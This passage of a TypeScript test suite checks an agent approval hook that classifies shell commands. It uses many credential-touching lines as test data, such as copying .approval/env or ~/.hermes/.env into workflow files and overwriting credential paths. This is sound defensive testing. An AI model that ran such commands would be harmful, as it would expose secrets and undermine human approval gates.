      ["--out=$X/.approval/env notes.txt", [CRED, UNKNOWN]],
      [".approval/env --out=$X/.approval/env", [CRED, UNKNOWN]],
      ["~/.hermes/.env ~/.hermes/.env*", [CRED, UNKNOWN]],
      // A glob under the gate's directory is a policy.core path of its own:
      // it outranks the credential and the line is refused.
      [".approval/env .approval/env*", ["refused unclassified"]],
      // An attached option prefix is not a `key=` prefix: the word is built.
      ["-i~/.hermes/.env notes.txt", [CRED, UNKNOWN]],
    ] as const) {
      const line = `${program} ${words}`;
      assert.deepEqual(pure(line, TWO_ROUTES), want, line);
    }
  }
  // A secret-looking name the line itself assigns a workflow path to.
  assert.deepEqual(pure("X_TOKEN=.github/workflows/ci.yml; command cp .approval/env $X_TOKEN", TWO_ROUTES), [
    "read.shell assignment",
    CRED,
    UNKNOWN,
  ]);
  // An `export` of that path is refused on its own (no rule), so the line is.
  assert.deepEqual(pure("export X_TOKEN=.github/workflows/ci.yml; command cp .approval/env $X_TOKEN", TWO_ROUTES), ["refused unclassified"]);
  // As spelled: main's answer, the credential rule alone.
  for (const line of ["command cp $APPROVAL_TG_TOKEN notes.txt", "frobnicate --token $APPROVAL_TG_TOKEN"]) {
    assert.deepEqual(spelledPure(line, TWO_ROUTES), [ENV], line);
  }
});

test("a target the shell builds beside a credential read: the order, one entry per class, and what does not move", () => {
  for (const [line, want] of [
    // The credential class, then the classes the branch named before, then the new ones.
    ["frobnicate .approval/env $X .github/workflows/ci.yml", [CRED, "policy.edit.ci protected-path", UNKNOWN]],
    ["frobnicate -o.github/workflows/ci.yml --to=design/x .approval/env", [CRED, "policy.edit.design protected-path", "policy.edit.ci protected-path"]],
    ["frobnicate -odesign/x .approval/env $X *.md", [CRED, "policy.edit.design protected-path", UNKNOWN]],
    // One entry per class.
    ["frobnicate .approval/env $X *.md CLAUDE.md", [CRED, "policy.edit protected-path", UNKNOWN]],
    // A value that outranks the credential class: refused, as its own word is.
    ["frobnicate --out=APPROVAL.md .approval/env $X", ["refused unclassified"]],
    ["frobnicate -oAPPROVAL.md .approval/env $X", ["refused unclassified"]],
    // A literal credential path is the read, not an unknown target.
    ["command cp ~/.hermes/.env notes.txt", [CRED]],
    ["frobnicate --in=.approval/env notes.txt", [CRED]],
    // Where the rest of the walk answers, its answer stands.
    ["cp .approval/env $X", [CRED, UNKNOWN]],
    // (#686's glob reading of the copy's destination, as main answers it.)
    ["cp .approval/env .gith*/workflows/ci.yml", [CRED, "policy.edit.ci protected-path", "policy.edit protected-path"]],
    // Behind a wrapper the walk refuses, and the pattern is a target the
    // shell builds: the unknown target, then what the pattern may name, as
    // plain `cp` reads it (build-1's S2 on #706).
    ["command cp .approval/env .gith*/workflows/ci.yml", [CRED, UNKNOWN, "policy.edit.ci protected-path", "policy.edit protected-path"]],
    ["cat .approval/env $X", [CRED]],
    ["base64 .approval/env *.md", [CRED]],
    // No credential read, a refusal above the credential tier, a path that
    // outranks the credential class: refused, as they were.
    ["frobnicate notes.txt $X", ["refused unclassified"]],
    ["command cp notes.txt -o.github/workflows/ci.yml", ["refused unclassified"]],
    ["sudo cp .approval/env $X", ["refused opaque"]],
    ["frobnicate .approval/env APPROVAL.md $X", ["refused unclassified"]],
    ["frobnicate .approval/env .approval/log/x *.md", ["refused unclassified"]],
  ] as const) {
    assert.deepEqual(pure(line, TWO_ROUTES), want, line);
  }
});

/** `account.credential` unattended, the workflow folder a tap, design unattended. */
const POLICY_CREDENTIAL_LIGHT = [
  ...POLICY_HEAD,
  "protected_paths:",
  "  - { path: design/, class: policy.edit.design }",
  "  - { path: .github/workflows/, class: policy.edit.ci }",
  "classes:",
  ...POLICY_TAIL,
  "  account.credential:",
  "    autonomy: autonomous",
  "  policy.edit.design:",
  "    autonomy: autonomous",
  "  policy.edit.ci:",
  "    autonomy: manual",
  "```",
  "",
].join("\n");

test("through the real hook, a credential read that writes a workflow waits for the workflow's tap", { skip }, () => {
  const dir = attestedLab(POLICY_CREDENTIAL_LIGHT);
  for (const command of [
    "cp .approval/env .github/workflows/ci.yml",
    "tee .github/workflows/ci.yml < .approval/env",
    "cp .approval/env design/x .github/workflows/ci.yml",
  ]) {
    const decision = decide(dir, bash(command));
    assert.equal(strictness(decision), 1, `${command}: ${decision.permission} ${decision.reason}`);
    assert.match(decision.reason, /:policy\.edit\.ci within /u, command);
  }
  // A credential read with no protected target, or a design one, runs as
  // the policy says it does.
  for (const command of ["cp .approval/env notes.txt", "cp .approval/env design/x"]) {
    const decision = decide(dir, bash(command));
    assert.equal(decision.permission, "allow", `${command}: ${decision.reason}`);
  }
});

test("through the real hook, a wrapper in front of the copy does not take the workflow's tap away", { skip }, () => {
  const dir = attestedLab(POLICY_CREDENTIAL_LIGHT);
  for (const command of [
    "command cp .approval/env .github/workflows/ci.yml",
    "nice cp .approval/env .github/workflows/ci.yml",
    "ditto .approval/env .github/workflows/ci.yml",
    "python3 x.py .approval/env .github/workflows/ci.yml",
    "frobnicate --out=.github/workflows/ci.yml .approval/env",
  ]) {
    const decision = decide(dir, bash(command));
    assert.equal(strictness(decision), 1, `${command}: ${decision.permission} ${decision.reason}`);
    assert.match(decision.reason, /:policy\.edit\.ci within /u, command);
  }
  // The same wrappers with no protected target run as the policy says a
  // credential read does, as they did.
  for (const command of ["command cp .approval/env notes.txt", "ditto .approval/env design/x"]) {
    const decision = decide(dir, bash(command));
    assert.equal(decision.permission, "allow", `${command}: ${decision.reason}`);
  }
});

test("through the real hook, a target the shell builds behind a wrapper is not run as a credential read alone", { skip }, () => {
  const dir = attestedLab(POLICY_CREDENTIAL_LIGHT);
  // `policy.core` is at this policy's default, manual: the wait for its tap
  // times out. On main both ran as `account.credential`, autonomous here.
  for (const command of ["command cp .approval/env $X", "frobnicate -o.github/workflows/ci.yml .approval/env"]) {
    const decision = decide(dir, bash(command));
    assert.equal(strictness(decision), 1, `${command}: ${decision.permission} ${decision.reason}`);
    assert.doesNotMatch(decision.reason, /^autonomous/u, command);
  }
  // The same wrapper with a quoted literal target runs as the policy says a
  // credential read does, as it did.
  const control = decide(dir, bash("command cp .approval/env '$X'"));
  assert.equal(control.permission, "allow", control.reason);
});

test("a credential read is walked once: it costs about what the same line with an ordinary file costs", (t) => {
  // The credential answer goes on with the walk it would have taken without
  // the credential word, and its protected scan is the one the credential
  // tier already made, so the line is walked once. A ratio of CPU time over
  // 64 KiB of plain words. With the protected scan made a second time the
  // line costs 1.3 to 1.6 of its control; the rest of the walk without that
  // scan costs too little beside the lexing to show here, made once or twice.
  //
  // Every word is distinct (`x0 x1 x2 …`). The control's credential check
  // judges each of its words, as the credential line's side scan judges each
  // of its own. With one word repeated, a check that judges a word once
  // (#682's, in `credentialTouch`) skipped all but one on the control alone,
  // and the control became cheaper than the work it stands for.
  //
  // Timed by medianCostRatio (above): on GitHub's runner 120 pairs read 0.92
  // to 1.00; with the credential side given 1.5 times the work, 40 pairs read
  // 1.40 to 1.57 (18 samples each, run 45557906118).
  const SIZE = 64 * 1024;
  let words = "";
  for (let at = 0; words.length < SIZE; at += 1) words += `x${at} `;
  const copy = medianCostRatio(
    () => classifyCommand(`cp notes.txt design/x ${words}`, TWO_ROUTES),
    () => classifyCommand(`cp .approval/env design/x ${words}`, TWO_ROUTES),
    40,
  );
  assert.ok(copy <= 1.2, `cp: the median of 40 pairs is ${copy.toFixed(3)} of the control`);
  assert.deepEqual(pure(`cp .approval/env design/x ${"x ".repeat(8)}`, TWO_ROUTES), [CRED, "policy.edit.design protected-path"]);
  // With #686 in, a copy's landings cost the control most of its time, so a
  // second text scan no longer shows on the copy (the pair reads 0.69 to 0.79
  // on the runner either way). A program with no copy plan has no landings:
  // there a scan made twice shows, so that pair is the one that guards it,
  // and it takes the 120 rounds.
  const plain = medianCostRatio(
    () => classifyCommand(`node x.js notes.txt design/x ${words}`, TWO_ROUTES),
    () => classifyCommand(`node x.js .approval/env design/x ${words}`, TWO_ROUTES),
    120,
  );
  t.diagnostic(`cost ratios, the medians of the pairs: cp ${copy.toFixed(3)}, node ${plain.toFixed(3)} (bound 1.2)`);
  assert.ok(plain <= 1.2, `node: the median of 120 pairs is ${plain.toFixed(3)} of the control`);
  assert.deepEqual(pure(`node x.js .approval/env design/x ${"x ".repeat(8)}`, TWO_ROUTES), [CRED, "policy.edit.design protected-path"]);
});

// ---------------------------------------------------------------------------
// With #686 (GLOB-WRITE) in: beside a credential answer, the segment's other
// words are judged by #686's write rules (a glob or a `${…}` default in a
// target, a copy's landings and guarded destinations, a read's own output),
// and the words that are the credential read stay out of those scans as they
// stay out of the text scan. So a credential line answers the credential
// class, then the protected classes the same line with an ordinary file
// takes; as spelled, the credential class alone, as main 9122cb3e answers.
// ---------------------------------------------------------------------------

/** `[line, what the folded reading adds after the credential class]`. */
const CREDENTIAL_GLOB_WRITE: readonly (readonly [string, readonly string[]])[] = [
  // A glob in the copy's destination, and in a writer's operand.
  ["cp .approval/env .gith*/workflows/ci.yml", ["policy.edit.ci protected-path", "policy.edit protected-path"]],
  ["tee .gith?b/workflows/ci.yml < .approval/env", ["policy.edit.ci protected-path"]],
  ["cp .approval/env d*/x", ["policy.edit.design protected-path"]],
  ["cp .approval/env APPROVAL.m?", ["policy.core protected-path"]],
  ["cp .approval/env ~/.hermes/[!Z]uth.json", ["policy.core protected-path"]],
  ["cp -t .gith*/workflows/ .approval/env", ["policy.edit.ci protected-path", "policy.edit protected-path"]],
  // A `${…}` default the shell may substitute: the copy-unknown answer reads it.
  ["cp .approval/env ${X:-.github/workflows/ci.yml}", ["policy.core copy-target-unknown", "policy.edit.ci protected-path"]],
  ["tee ${Y:-design/x} < .approval/env", ["policy.edit.design protected-path"]],
  // A copy into a guarded directory: its landings and the directory's own class.
  ["cp .approval/env .github/workflows/", ["policy.edit.ci protected-path"]],
  ["cp .approval/env .github/", ["policy.edit protected-path", "policy.edit.ci protected-path"]],
  ["cp .approval/env evil/settings.json .cl*/", ["policy.core protected-path"]],
  ["rsync -a .approval/env .github/", ["policy.edit protected-path", "policy.edit.ci protected-path"]],
  // A read-class command's own output.
  ["sort -o .github/workflows/ci.yml .approval/env", ["policy.edit.ci protected-path"]],
];

test("beside a credential read, #686's write rules judge the other words: the credential class, then the ordinary file's protected classes", () => {
  for (const [line, added] of CREDENTIAL_GLOB_WRITE) {
    assert.deepEqual(pure(line, TWO_ROUTES), [CRED, ...added], line);
    // The same line copying an ordinary file: the same protected classes, in
    // the same order, each once.
    const ordinary = pure(line.replaceAll(".approval/env", "notes.txt"), TWO_ROUTES).filter(
      (entry) => entry.endsWith(" protected-path") || entry.endsWith(" copy-target-unknown"),
    );
    assert.deepEqual(added, ordinary.filter((entry, at) => ordinary.indexOf(entry) === at), line);
    // As spelled: the credential class alone, as main answers.
    assert.deepEqual(spelledPure(line, TWO_ROUTES), [CRED], line);
  }
});

// The eleven cells of CLAIMS L62502: build-1's N3 on #701 (the true-class
// table's six short cells, L62493) and M1 on #682 (five). A credential path in
// a copy's destination slot was read as the credential READ, so a line that
// writes the gate's environment map, its vault or keys, or a Hermes
// credential file answered `account.credential` alone and never the class a
// write of that path takes. `[line, its control without the write]`.
const CREDENTIAL_DESTINATION_CELLS: readonly (readonly [string, string])[] = [
  ["cp ~/.hermes/.env .approval/env", "cp ~/.hermes/.env notes.txt"],
  ["cp ~/.hermes/.env .approval/{env,zz}", "cp ~/.hermes/.env {notes,zz}.txt"],
  ['cp ~/.hermes/.env ".approval/env"', 'cp ~/.hermes/.env "notes.txt"'],
  ["cp .approval/env ~/.hermes/auth.json", "cp .approval/env notes.txt"],
  ["cp .approval/env ~/.hermes/{auth.json,zz}", "cp .approval/env {notes,zz}.txt"],
  ['cp .approval/env ~/".hermes/auth.json"', 'cp .approval/env ~/"notes.txt"'],
  ["cp README.md .approval/env", "cp README.md notes.txt"],
  ["cp README.md .approval/keys/k1", "cp README.md keys/k1"],
  ["cp README.md .approval/vault.enc", "cp README.md vault.enc"],
  ["cp README.md ~/.hermes/auth.json", "cp README.md ~/auth.json"],
  ["cp README.md ~/.hermes/.env", "cp README.md ~/.env"],
];

test("a copy that writes a credential path reports the class that write takes (the eleven cells of CLAIMS L62502)", () => {
  for (const [line, control] of CREDENTIAL_DESTINATION_CELLS) {
    const got = pure(line, TWO_ROUTES);
    // The write's class answers first (it outranks the credential class, as
    // `cp .approval/env APPROVAL.md` does); the credential touch rides beside it.
    assert.deepEqual(got, ["policy.core protected-path", CRED], line);
    // As spelled: main's answer, the credential class alone.
    assert.deepEqual(spelledPure(line, TWO_ROUTES), [CRED], line);
    // The same copy without the credential destination: as it was.
    const want = control.includes(".approval/env") || control.includes(".hermes/.env") ? [CRED] : ["files.write.workspace workspace-write"];
    assert.deepEqual(pure(control, TWO_ROUTES), want, control);
  }
  // The other copy tools and spellings of M1.
  for (const line of [
    "cp -f README.md ~/.hermes/.env",
    "rsync README.md ~/.hermes/auth.json",
    "cp README.md ~/.hermes/hermes-agent/.env",
    "cp README.md ~/.hermes/.env.local",
  ]) {
    assert.deepEqual(pure(line, TWO_ROUTES), ["policy.core protected-path", CRED], line);
  }
  // Each names the destination as the written path.
  const classified = classifyCommand("cp ~/.hermes/.env .approval/env", TWO_ROUTES);
  assert.equal(classified.ok, true);
  if (classified.ok) {
    assert.deepEqual(classified.segments.map((segment) => segment.path), [".approval/env", "~/.hermes/.env"]);
  }
});

test("a copy into a credential path keeps every class main gave it, and the forms that already reached the class are unmoved", () => {
  for (const [line, want] of [
    // Which word is written is unknown (a word the shell may turn into an
    // option, an option the table does not know): main's whole answer, in
    // main's order, and the class of each credential path it may write ADDED
    // after it, fail closed. Nothing main reports is deferred or lost.
    ["cp --frob README.md .approval/env", [CRED, "policy.core protected-path"]],
    ["rsync --some-new-flag README.md .approval/env", [CRED, "policy.core protected-path"]],
    // (policy.core is there already, as the copy-unknown class: one entry per class.)
    ["cp $X .approval/env", [CRED, UNKNOWN]],
    ["cp ~/.hermes/.env $X", [CRED, UNKNOWN]],
    ["cp ~/.hermes/.env ${X:-.github/workflows/ci.yml}", [CRED, UNKNOWN, "policy.edit.ci protected-path"]],
    // install refuses an option it does not know: the refusal stays.
    ["install -Z README.md .approval/env", ["refused unclassified"]],
    // A credential SOURCE behind an unreadable argv may be a destination too:
    // the fail-closed answer. With a readable argv the source is the read.
    ["cp --frob .approval/env notes.txt", [CRED, "policy.core protected-path"]],
    ["cp .approval/env notes.txt", [CRED]],
    // A `-t` destination that is the credential path: main gave the
    // credential and policy.core; now the write first.
    ["cp -t .approval/env notes.txt", ["policy.core protected-path", CRED]],
    // Already the write's class on main: a redirect, tee, mv, a path that outranks.
    ["echo x > .approval/env", ["policy.core redirect-protected"]],
    ["tee .approval/env", ["policy.core protected-path"]],
    ["mv a.txt .approval/env", ["policy.core protected-path"]],
    ["mv .approval/env .github/workflows/ci.yml", ["policy.core protected-path", "policy.edit.ci protected-path"]],
    ["cp .approval/env APPROVAL.md", ["policy.core protected-path", CRED]],
    // A credential SOURCE is the read: unmoved.
    ["cp .approval/env notes.txt", [CRED]],
    ["cp .approval/vault.enc /tmp/vault.enc", [CRED]],
    ["cp .approval/env .github/workflows/ci.yml", [CRED, "policy.edit.ci protected-path"]],
  ] as const) {
    assert.deepEqual(pure(line, TWO_ROUTES), want, line);
  }
  // Main's classes, as sets, are all still there.
  for (const line of ["cp $X .approval/env", "cp -t .approval/env notes.txt", "cp ~/.hermes/.env ${X:-.github/workflows/ci.yml}", "cp --frob README.md .approval/env"]) {
    const main = new Set(spelledPure(line, TWO_ROUTES).map((entry) => entry.split(" ")[0]));
    const head = new Set(pure(line, TWO_ROUTES).map((entry) => entry.split(" ")[0]));
    for (const cls of main) assert.ok(head.has(cls), `${line}: ${cls}`);
  }
});

test("a copy into a credential path writes it: the write's class first, the credential beside it, no landing under it", () => {
  // CLAIMS L62502 (build-1's N3 on #701, M1 on #682): the destination is not
  // the read. As spelled, main's answer: the credential class alone.
  for (const [line, want] of [
    ["cp notes.txt .approval/env", ["policy.core protected-path", CRED]],
    ["cp evil/settings.json .approval/env", ["policy.core protected-path", CRED]],
    ["cp -r evil/x .approval/env", ["policy.core protected-path", CRED]],
    ["cp .gith*/workflows/ci.yml .approval/env", ["policy.core protected-path", CRED]],
    // A protected SOURCE is still named, by the text scan, after them.
    ["cp design/x .approval/env", ["policy.core protected-path", CRED, "policy.edit.design protected-path"]],
    ["cp .github/workflows/ci.yml .approval/env", ["policy.core protected-path", CRED, "policy.edit.ci protected-path"]],
  ] as const) {
    assert.deepEqual(pure(line, TWO_ROUTES), want, line);
    assert.deepEqual(spelledPure(line, TWO_ROUTES), [CRED], line);
  }
});

test("through the real hook, a credential read that writes a workflow by a pattern or into its folder waits for the workflow's tap", { skip }, () => {
  const dir = attestedLab(POLICY_CREDENTIAL_LIGHT);
  // The checkout has the workflow folder, so a listing finds what the pattern names.
  mkdirSync(join(dir, ".github", "workflows"), { recursive: true });
  for (const command of [
    "cp .approval/env .gith*/workflows/ci.yml",
    "tee .gith?b/workflows/ci.yml < .approval/env",
    "cp .approval/env .github/workflows/",
  ]) {
    const decision = decide(dir, bash(command));
    assert.equal(strictness(decision), 1, `${command}: ${decision.permission} ${decision.reason}`);
    assert.match(decision.reason, /:policy\.edit\.ci[ ,]/u, command);
  }
  for (const command of ["cp .approval/env d*/x", "cp .approval/env notes.txt"]) {
    const decision = decide(dir, bash(command));
    assert.equal(decision.permission, "allow", `${command}: ${decision.reason}`);
  }
});

// ---------------------------------------------------------------------------
// The placeholder a `$(…)` leaves in a word is not a name: it is not folded,
// and a word that differs from its folded form only there runs one reading.
// ---------------------------------------------------------------------------

test("the fold leaves the substitution placeholder as it is, and folds the text around it", () => {
  const S = SUBSTITUTION_SENTINEL;
  assert.notEqual(S.toLowerCase(), S, "the placeholder has capitals, which is why this matters");
  assert.equal(foldFileName(S), S);
  assert.equal(foldFileName(`Approval${S}.MD`), `approval${S}.md`);
  assert.equal(foldFileName(`${S}${S}X${S}`), `${S}${S}x${S}`);
  assert.equal(foldFileName(foldFileName(`A${S}${LONG_S}`)), foldFileName(`A${S}${LONG_S}`));
  // Text that merely resembles it is folded like any other.
  assert.equal(foldFileName("${__APPROVAL_SUBST_}"), "${__approval_subst_}");
});

test("a word with a substitution runs one reading unless a name in it folds, and its answers are unmoved", () => {
  const readings = (command: string): number => eachNameReading(() => classifyCommand(command)).length;
  // Only the placeholder would differ: one reading. Each of these ran two.
  for (const command of [
    'echo x > "$(echo a)"',
    "echo x > .approval/$(echo a)",
    "echo x > .git/$(echo a)",
    'git push origin "$(echo main)"',
    "cat $(echo a)/.env",
    "cat .approval/$(echo a)",
  ]) {
    assert.equal(readings(command), 1, command);
  }
  // A name beside the substitution that does fold still runs both. (Build-6:
  // the spliced reading takes the equal claims it meets inside its own walk,
  // so it adds no reading of the line; review of b58db9ec, the cost lines.)
  assert.equal(readings("echo x > .APPROVAL/$(echo a)"), 2);
  assert.equal(readings("echo x > Approval.MD$(echo a)"), 2);
  // The answers, in both readings, are what they were, except that lead ruling
  // L62568 reads the substitution's output after a guarded folder as any text,
  // `log/x` too: the log's class answers, the folder's rides beside (the
  // spliced reading is the folded reading's alone).
  const LOG = "log.mutate redirect-protected";
  for (const [command, want] of [
    ['echo x > "$(echo a)"', ["files.write.workspace redirect-write"]],
    // Build-6 round two (automated security review, c): the spliced raise no
    // longer skips the segment's plain pass, whose class rides beside again
    // (#690's `patternAlso`), here the folder's own.
    ["echo x > .approval/$(echo a)", [LOG, WRITE_CORE, WRITE_CORE]],
    ["echo x > .APPROVAL/$(echo a)", [LOG, WRITE_CORE, WRITE_CORE, "files.write.workspace redirect-write"]],
    ["cat $(echo a)/.env", ["account.credential credential-path"]],
  ] as const) {
    assert.deepEqual(pure(command), want, command);
  }
  assert.deepEqual(spelledPure("echo x > .APPROVAL/$(echo a)"), ["files.write.workspace redirect-write"]);
  assert.deepEqual(spelledPure("echo x > .approval/$(echo a)"), [WRITE_CORE]);
});

test("a line of many folded segments costs about what the same line spelled canonically costs", () => {
  // Both readings run on the folded line and their segments are joined; the
  // join is keyed, so it stays linear in the number of segments. A ratio, for
  // the same reason as the Hermes test above. 1 MiB: a scanning join stays
  // cheap below about 10,000 segments and costs tens of seconds here.
  const SIZE = 1024 * 1024;
  const fill = (unit: string): string => unit.repeat(Math.ceil(SIZE / unit.length)).slice(0, SIZE - 40);
  const cpu = (run: () => void): number => {
    const start = process.cpuUsage();
    run();
    const used = process.cpuUsage(start);
    return (used.user + used.system) / 1e6;
  };
  const control = cpu(() => classifyCommand(fill("echo x > .cursor/hooks.json; ")));
  const spent = cpu(() => classifyCommand(fill(`echo x > .Cursor/hoo${KELVIN}s.json; `)));
  // Measuring only (#720's list): a relative cell with a constant of 1 CPU s.
  console.log(`# cost-line: FOLD many folded segments: ${spent.toFixed(3)} CPU s (control ${control.toFixed(3)}; relative bound ${(8 * control + 1).toFixed(3)}; node ${process.version})`);
  assert.ok(spent <= 8 * control + 1, `${spent.toFixed(3)} s against a control of ${control.toFixed(3)} s`);
});

// build-1's M1 on #706, the lead's ruling CLAIMS L62686: a copy INTO a
// credential path ADDS the class that write takes to the answer main gives
// the line, a union and never a swap. `[line, main 91f91756's answer, now]`:
// main's classes, in main's order, with `policy.core` first where main
// answered with the credential class itself.
const CRED_WRITE_UNION: readonly (readonly [string, readonly string[], readonly string[]])[] = [
  // rsync really writes its --log-file and its --temp-dir.
  ["rsync -a --log-file=.approval/log/events.jsonl README.md .approval/env", [CRED, "log.mutate protected-path"], ["policy.core protected-path", CRED, "log.mutate protected-path"]],
  ["rsync -a --temp-dir=.github/workflows README.md .approval/env", [CRED, "policy.edit protected-path"], ["policy.core protected-path", CRED, "policy.edit protected-path"]],
  ["rsync -a --log-file=~/.hermes/scripts/x.sh README.md .approval/env", [CRED, "cron.manage protected-path"], ["policy.core protected-path", CRED, "cron.manage protected-path"]],
  // Glob sources: GLOB-WRITE's readings of them stay.
  ["rsync -a --remove-source-files .appr*/log/ .approval/env", [CRED, "log.mutate protected-path"], ["policy.core protected-path", CRED, "log.mutate protected-path"]],
  ["rsync -a .gith*/ ~/.hermes/.env", [CRED, "policy.edit protected-path", "policy.edit.ci protected-path"], ["policy.core protected-path", CRED, "policy.edit protected-path", "policy.edit.ci protected-path"]],
  ["rsync ~/.hermes/scr*/x.sh .approval/env", [CRED, "cron.manage protected-path"], ["policy.core protected-path", CRED, "cron.manage protected-path"]],
  ["scp .gith*/workflows/ci.yml .approval/keys/k1", [CRED, "policy.edit.ci protected-path"], ["policy.core protected-path", CRED, "policy.edit.ci protected-path"]],
  // GLOB-WRITE reads every rsync operand as a write target, so this pure read
  // judges `~/.hermes/*` with no listing. #682's unknown answer (build-1's M2,
  // lead ruling L62483) says such a pattern may name any guarded name: main's
  // log.mutate and policy.core plus cron.manage (Hermes' scripts), policy.edit
  // and each route. That is stricter than main, never looser, as at L62588.
  ["rsync -a ~/.hermes/* .approval/env", [CRED, "policy.core protected-path", "log.mutate protected-path"], ["policy.core protected-path", CRED, "cron.manage protected-path", "policy.edit protected-path", "policy.edit.spec protected-path", "policy.edit.design protected-path", "log.mutate protected-path", "policy.edit.ci protected-path"]],
  // Main's walk ends on a branch that drops the credential touch: it is carried (build-1's m10).
  ["cp -t .approval/env APPROVAL.md", ["policy.core protected-path"], ["policy.core protected-path", CRED]],
  ["cp ~/.hermes/.env -t .approval s/env", ["policy.core protected-path", "log.mutate protected-path"], ["policy.core protected-path", CRED, "log.mutate protected-path"]],
  ["cp ~/.hermes/.env -t .approval -t .approval s/env", ["policy.core protected-path", "log.mutate protected-path"], ["policy.core protected-path", CRED, "log.mutate protected-path"]],
  // A landing under a directory where any name is credential material.
  ["cp .approval/env s/k1 .approval/keys/", [CRED], ["policy.core protected-path", CRED]],
  // Main's answer is another protected class: the write's class is added after it.
  ["cp .approval/log/x .approval/env", ["log.mutate protected-path", CRED], ["log.mutate protected-path", CRED, "policy.core protected-path"]],
  ["cp .approval/log/x ~/.hermes/auth.json", ["log.mutate protected-path", CRED], ["log.mutate protected-path", CRED, "policy.core protected-path"]],
];

test("a copy into a credential path keeps every class main gave it and adds the write's (build-1's M1 on #706)", () => {
  for (const [line, main, want] of CRED_WRITE_UNION) {
    const got = pure(line, TWO_ROUTES);
    assert.deepEqual(got, want, line);
    for (const entry of main) assert.ok(got.includes(entry), `${line}: ${entry} lost`);
  }
  // The sources land in the last directory named (GNU cp refuses a second
  // `-t`): a landing in an earlier one adds nothing, and main's answer stands.
  assert.deepEqual(pure("cp ~/.hermes/.env -t .approval -t notes s/env", TWO_ROUTES), ["policy.core protected-path", "log.mutate protected-path"]);
  // Only a name that can end a credential path lands as one; its spelling in
  // another case does too. Main's answer for each: policy.core and the log.
  const mainT = ["policy.core protected-path", "log.mutate protected-path"];
  for (const name of ["ENV", "Env.local", "vault.enc"]) {
    assert.deepEqual(pure(`cp ~/.hermes/.env -t .approval s/README.md s/${name}`, TWO_ROUTES), ["policy.core protected-path", CRED, "log.mutate protected-path"], name);
  }
  for (const name of ["README.md", "envoy", "enſ", "keys.txt"]) {
    assert.deepEqual(pure(`cp ~/.hermes/.env -t .approval s/${name}`, TWO_ROUTES), mainT, name);
  }
});

/** The read's policy LM: the credential unattended, `policy.core` a tap, the log, cron and workflow classes human-only. */
const POLICY_LM = [
  ...POLICY_HEAD,
  "protected_paths:",
  "  - { path: .github/workflows/, class: policy.edit.ci }",
  "classes:",
  ...POLICY_TAIL,
  "  account.credential:",
  "    autonomy: autonomous",
  "  policy.core:",
  "    autonomy: manual",
  "  log.mutate:",
  "    autonomy: human-only",
  "  cron.manage:",
  "    autonomy: human-only",
  "  policy.edit:",
  "    autonomy: human-only",
  "  policy.edit.ci:",
  "    autonomy: human-only",
  "```",
  "",
].join("\n");

test("through the real hook, a copy into a credential path is refused where main refused it (build-1's M1 on #706, policy LM)", { skip }, () => {
  const dir = attestedLab(POLICY_LM);
  for (const [command, cls] of [
    ["rsync -a --log-file=.approval/log/events.jsonl README.md .approval/env", "log.mutate"],
    ["rsync -a --temp-dir=.github/workflows README.md .approval/env", "policy.edit"],
    ["rsync -a --log-file=~/.hermes/scripts/x.sh README.md .approval/env", "cron.manage"],
  ] as const) {
    const decision = decide(dir, bash(command));
    assert.equal(decision.permission, "deny", `${command}: ${decision.reason}`);
    assert.match(decision.reason, new RegExp(`^hook-class-human-only: class ${cls.replace(/\./gu, "\\.")} `, "u"), command);
  }
});

test("a copy into a credential path with many -t targets or many sources costs about what main's walk costs (build-1's M2 and S5 on #706)", () => {
  // The landing loop was sources times destinations; now each word is judged
  // once. 64 KiB, CPU time, each side the least of three runs, against the
  // same line with an ordinary source (the walk main makes).
  const cpu = (run: () => void): number => {
    const start = process.cpuUsage();
    run();
    const used = process.cpuUsage(start);
    return (used.user + used.system) / 1e6;
  };
  const least = (run: () => void): number => Math.min(cpu(run), cpu(run), cpu(run));
  const fill = (head: string, unit: (at: number) => string): string => {
    let line = head;
    for (let at = 0; line.length < 64 * 1024; at += 1) line += unit(at);
    return line;
  };
  for (const unit of [(at: number) => ` -t .approval s${at}/env`, (at: number) => ` -t .approval/keys${at} s${at}/env`, (at: number) => ` -t d${at}/.approval s${at}/env.${at}`]) {
    const line = fill("cp ~/.hermes/.env", unit);
    const control = least(() => classifyCommand(fill("cp notes.txt", unit), TWO_ROUTES));
    const spent = least(() => classifyCommand(line, TWO_ROUTES));
    // Measuring only (#720's list): a relative cell with a constant of 0.1 CPU s.
    console.log(`# cost-line: FOLD many -t ${line.slice(18, 40)}: ${spent.toFixed(3)} CPU s (control ${control.toFixed(3)}; relative bound ${(2 * control + 0.1).toFixed(3)}; node ${process.version})`);
    assert.ok(spent <= 2 * control + 0.1, `${line.slice(0, 60)}: ${spent.toFixed(3)} s against ${control.toFixed(3)} s`);
  }
});

// build-1's S3 on #706: a credential READ spelled as a glob, handed to a
// program that only reads its operands, is the read, as its literal spelling
// is; the spelling alone must not move the class. Anywhere a glob may land in
// a slot the program WRITES it stays a target the shell builds (the security
// review of this fold).
test("a credential read spelled as a glob is the read where the program only reads (build-1's S3 on #706)", () => {
  for (const line of [
    "less ~/.hermes/profiles/*/auth.json",
    "less ~/.hermes/profiles/?/auth.json",
    "more ~/.hermes/profiles/*/.env",
    "hexdump ~/.hermes/profiles/*/.env",
    "less .approval/keys/*",
    "less ~/.hermes/profiles/*/auth.json notes.txt",
    "less ~/.hermes/auth.json",
  ]) {
    assert.deepEqual(pure(line, TWO_ROUTES), [CRED], line);
  }
  for (const [line, want] of [
    // A pattern that may match anything else stays a built target.
    ["less .approval/vault*", [CRED, UNKNOWN]],
    ["less ~/.hermes/profiles/**/auth.json", [CRED, UNKNOWN]],
    ["less ~/.hermes/profiles/[ab]/auth.json", [CRED, UNKNOWN]],
    ["less ~/.hermes/hermes-agent/.env.*", [CRED, UNKNOWN]],
    ["less ~/.hermes/profiles/*/auth.json *.md", [CRED, UNKNOWN]],
    ["less ~/.hermes/profiles/*/auth.json $X", [CRED, UNKNOWN]],
    // A program that writes an operand (`xxd in out`), a wrapper, a program
    // with no rule: the glob's last match may be written.
    ["xxd ~/.hermes/profiles/*/.env", [CRED, UNKNOWN]],
    ["command cp ~/.hermes/profiles/*/auth.json", [CRED, UNKNOWN]],
    ["nice mv ~/.hermes/profiles/*/.env", [CRED, UNKNOWN]],
    ["frobnicate ~/.hermes/profiles/*/auth.json", [CRED, UNKNOWN]],
    ["command less ~/.hermes/profiles/*/auth.json", [CRED, UNKNOWN]],
    // The seat's design points: no exemption for a secret-named variable or a `~`.
    ["./deploy.sh $APPROVAL_TG_TOKEN", [ENV, UNKNOWN]],
    ["python3 x.py .approval/env ~", [CRED, UNKNOWN]],
  ] as const) {
